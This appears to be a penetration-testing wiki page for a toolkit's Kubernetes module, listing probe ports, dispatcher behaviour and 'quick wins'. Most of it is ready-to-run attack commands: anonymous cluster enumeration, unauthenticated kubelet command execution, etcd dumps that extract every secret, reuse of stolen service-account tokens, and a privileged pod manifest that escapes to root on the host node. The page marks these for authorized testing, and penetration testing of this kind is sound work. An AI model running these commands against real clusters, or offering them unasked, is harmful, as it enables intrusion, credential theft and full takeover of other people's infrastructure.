---
service: kubernetes
title: Kubernetes
ports: 6443, 8080, 10250, 10255, 10256, 2379, 2380
aliases: k8s, kube, kubectl, kube-apiserver, kubelet, kube-proxy, etcd
---

# Kubernetes — quick wins

**When you see it:** 6443/tcp open (kube-apiserver, TLS), 8080/tcp open (legacy
insecure apiserver, pre-1.20), 10250/tcp (kubelet HTTPS), 10255/tcp (kubelet
read-only, removed in 1.22+), or 10256/tcp (kube-proxy) — probe each independently.
Anonymous access to any of these ports is a critical misconfiguration.

**Classify the exact 200 endpoint before escalating:** the aranum dispatcher reports
service-detected on a 200 from `/version` or `/healthz` (which are only
fingerprints — they do not prove exec, read, or write), but will also emit the
"pod listing / exec endpoint exposed" kubelet finding on a 200 from `/metrics` or
`/healthz` despite never probing `/run` or `/exec`. Treat a hit on
`/pods`, `/nodes`, `/services`, `/secrets`, or `/stats/summary` as materially
different from a hit on `/version` alone — and if authentication is required and a
token is available, the correct next step is to re-run the dispatcher with
`K8S_TOKEN=…` set (see "aranum helpers" below), which it will send as a bearer
token on every subsequent request and which will suppress the 6443 "anonymous"
finding when enumeration succeeds under that identity. A 403 is silently discarded
by the dispatcher; only a 401 containing a Kubernetes `Status` JSON body is
treated as a confirmed service.

> Authorized testing only. Triage is read-only; steps marked ✏️ create pods, extract
> secrets, or execute code — confirm scope and clean up created resources afterwards.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-kubernetes.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-kubernetes.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `6443, 8080, 10250, 10255, 10256, 2379, 2380`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — Kubernetes API reachability
- **2 / enumeration** — Cluster access checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# kube-apiserver — anonymous access check
curl -sk https://H:6443/version                    # returns {"major":"1",...} if open
curl -sk https://H:6443/api/v1/pods                # 200 = anonymous read, 403/401 = auth required
# Legacy insecure apiserver (pre-1.20, HTTP no auth):
curl -s http://H:8080/api/v1/namespaces

# kubelet — list all pods on the node
curl -sk https://H:10250/pods | python3 -m json.tool | grep '"name"'
# kubelet read-only (10255, no auth, pods/metrics/healthz/stats):
curl -s http://H:10255/pods
curl -s http://H:10255/stats/summary
curl -s http://H:10255/metrics
curl -s http://H:10255/healthz

# kube-proxy (10256, no auth, health only — host identification):
curl -s http://H:10256/healthz

# etcd — check if TLS is required
curl -sk https://H:2379/version
curl -s http://H:2379/version                      # plaintext etcd (misconfigured)
# (The aranum kubernetes dispatcher does NOT probe etcd — 2379/2380 fall through
# to the generic HTTPS /version check. Use `enum-etcd.sh` for real etcd triage.)

# Optional: run kube-hunter for broad surface map (NOT invoked by the aranum
# kubernetes dispatcher — curl is the only external tool it calls):
docker run -it --rm aquasec/kube-hunter --remote H
```

## Quick wins

### Anonymous kubectl — full cluster enum
```sh
kubectl --server=https://H:6443 --insecure-skip-tls-verify \
  --username="" --password="" get nodes,pods,svc,secrets -A
# Shorthand if anonymous auth returns results:
kubectl --server=https://H:6443 -k auth can-i --list --as=system:anonymous
```
*Why:* if `system:anonymous` has any RBAC bindings (common on misconfigured clusters or
pre-1.20 installs with `--anonymous-auth=true`), you get the full resource picture
without credentials.

### kubelet unauthenticated exec ✏️
```sh
# List pods on the node:
curl -sk https://H:10250/pods | python3 -m json.tool | \
  python3 -c "import sys,json; [print(p['metadata']['namespace'],p['metadata']['name'],
  p['spec']['containers'][0]['name']) for p in json.load(sys.stdin)['items']]"

# Execute command in a pod (replace NS, POD, CTR with values from above):
curl -sk https://H:10250/run/NS/POD/CTR -d "cmd=id"
# Or use kubeletctl (handles streaming properly):
kubeletctl --server H exec "id" -n NS -p POD -c CTR
```
*Why:* kubelet with `--anonymous-auth=true` and `--authorization-mode=AlwaysAllow`
(cluster-created nodes sometimes ship this way) allows direct command execution in any
pod on that node without any credentials.

### etcd unauthenticated dump → extract all secrets ✏️
```sh
# Dump all keys (plaintext etcd):
ETCDCTL_API=3 etcdctl --endpoints=http://H:2379 get / --prefix --keys-only | head -50
# Pull all Kubernetes secrets (base64-encoded values):
ETCDCTL_API=3 etcdctl --endpoints=http://H:2379 get /registry/secrets --prefix \
  | strings | grep -A 5 "password\|token\|secret"
# TLS etcd without client cert enforcement:
ETCDCTL_API=3 etcdctl --endpoints=https://H:2379 \
  --insecure-skip-tls-verify get /registry/secrets --prefix
```
*Why:* etcd stores the entire cluster state in plaintext — every Kubernetes Secret,
ServiceAccount token, and kubeconfig is directly readable. No RBAC applies; etcd access
bypasses the API server entirely.

### Service account token abuse ✏️
```sh
# From inside a compromised pod — extract the auto-mounted token:
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
# Use it against the API server:
kubectl --server=https://kubernetes.default.svc --token="$TOKEN" \
  --certificate-authority=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  auth can-i --list
# From outside — if you extracted a token via kubelet or etcd:
kubectl --server=https://H:6443 --insecure-skip-tls-verify \
  --token="EXTRACTED_TOKEN" get secrets -A
```
*Why:* every pod gets a ServiceAccount token by default; many clusters bind
`cluster-admin` to the default SA (especially Helm-installed apps), giving full cluster
control from any compromised pod.

### Kubernetes dashboard — anonymous access ✏️
```sh
# Dashboard typically accessible via NodePort or kubectl proxy:
curl -sk https://H:NODEPORT/api/v1/namespaces/kubernetes-dashboard/services/\
https:kubernetes-dashboard:/proxy/
# Or via kubectl proxy (if you have a token):
kubectl proxy --port=8001 &
curl http://127.0.0.1:8001/api/v1/namespaces/kubernetes-dashboard/services/\
https:kubernetes-dashboard:/proxy/
# Skip login button check — some versions allow "Skip" for token-less access.
```
*Why:* the Kubernetes dashboard with anonymous access or "skip" enabled gives a GUI over
the full cluster API — create pods, exec into containers, and read secrets from the browser.

### Privileged pod escape to host ✏️
```sh
# If you can create pods (anonymous or via captured token):
kubectl --server=https://H:6443 -k apply -f - <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: hostmount
  namespace: default
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: shell
    image: alpine
    command: ["nsenter", "--mount=/proc/1/ns/mnt", "--", "sh"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host
  volumes:
  - name: host
    hostPath:
      path: /
EOF
kubectl --server=https://H:6443 -k exec -it hostmount -- chroot /host sh
```
*Why:* a privileged pod with `hostPID` and the host `/` mounted uses `nsenter` to enter
the host mount namespace — equivalent to root on the underlying node.

## aranum helpers
- `aranumtoolkit/network/enum-kubernetes.sh` — probes the kube-apiserver
  (`/version`, `/api/v1/nodes`, `/api/v1/pods`, `/api/v1/namespaces`,
  `/api/v1/secrets`, `/api/v1/services`, plus `/api/v1/configmaps` on 8080),
  kubelet on 10250/10255 (`/pods`, `/stats/summary`, `/metrics`, `/healthz`), and
  kube-proxy on 10256 (`/healthz`). Supports `K8S_TOKEN=<bearer>` to attach an
  Authorization header on every request — re-run with that set when a 401 response
  carries a `Status` body. The dispatcher does **not** probe etcd (2379/2380 fall
  through to generic HTTPS `/version`) and does **not** invoke kube-hunter; `curl`
  is the only external tool it calls.
- `aranumtoolkit/network/enum-etcd.sh` — dedicated etcd enumeration (key dump,
  membership, version).

## Gotchas
- 6443 returning 401/403 does not mean anonymous access is off — check `can-i --list
  --as=system:anonymous` explicitly; RBAC misconfigs sometimes grant resources to
  unauthenticated users via `ClusterRoleBinding` to `system:unauthenticated`.
- kubelet on 10250 requires HTTPS even when `--anonymous-auth=true`; always use `-k` /
  `--insecure` with curl — the self-signed cert will otherwise reject the connection.
- Port 10255 (read-only kubelet) has been removed in Kubernetes 1.22+ but is present on
  older managed clusters (GKE, AKS, EKS older node groups).
- The insecure apiserver on 8080 was removed in Kubernetes 1.20 — only found on
  on-premise installs running pre-1.20.
- etcd in managed cloud clusters (GKE, EKS, AKS) is not network-accessible from outside
  the control plane — focus on apiserver and kubelet in those environments.
- Clean up created pods (`kubectl delete pod hostmount`) immediately after testing; stray
  privileged pods on production clusters are a serious incident trigger.

## Sources
- HackTricks Cloud "Pentesting Kubernetes Services"; Hackviser Kubernetes API Pentesting;
  CloudSecDocs Kubelet Exploit; HackingDream Kubernetes Penetration Testing Guide 2026;
  aquasecurity/kube-hunter documentation.

`kubectl` is optional, but without `curl` the dispatcher skips both the `/version` probe and the token-whoami check with a missing-tool note; install curl before running.

The `/version` response carries `gitVersion` and `platform` — the dispatcher emits a product fingerprint line with the detected Kubernetes platform (upstream vs OpenShift vs EKS) and server software identifier.

<!-- rev10:capabilities:start -->
<!-- synced from enum-kubernetes.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`curl`

### CVEs / KB references

- [CVE-2018-1002105](https://nvd.nist.gov/vuln/detail/CVE-2018-1002105)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** HONEST-SKIP — no free rootless real implementation of this protocol exists on Docker Hub or in Debian stable, so the v8 sweep does not run `enum-kubernetes.sh` against a live daemon.

**Why skipped:** A rootless free kube-apiserver / kindest-node deployment is not available: kindest/node and rancher/k3s both require --privileged + kernel container-runtime features that OPSEC §9 bars in the sweep. No userspace rootless kube-apiserver binary exists outside full kind / k3s. Dispatcher is validated at the unit-test level in tests/ instead.

A HONEST-SKIP row is explicitly **not** a live validation. The dispatcher continues to be covered by unit tests under `aranumtoolkit/tests/` that parse captured real-response fixtures extracted from real engagement evidence. To promote this dispatcher to REAL-DAEMON, we would need a free rootless upstream implementation of the protocol; see the OPSEC §9 and Docker-image hunt log in the v0.36.27 release notes for the alternatives that were evaluated and rejected.

<!-- v8_validation:end -->

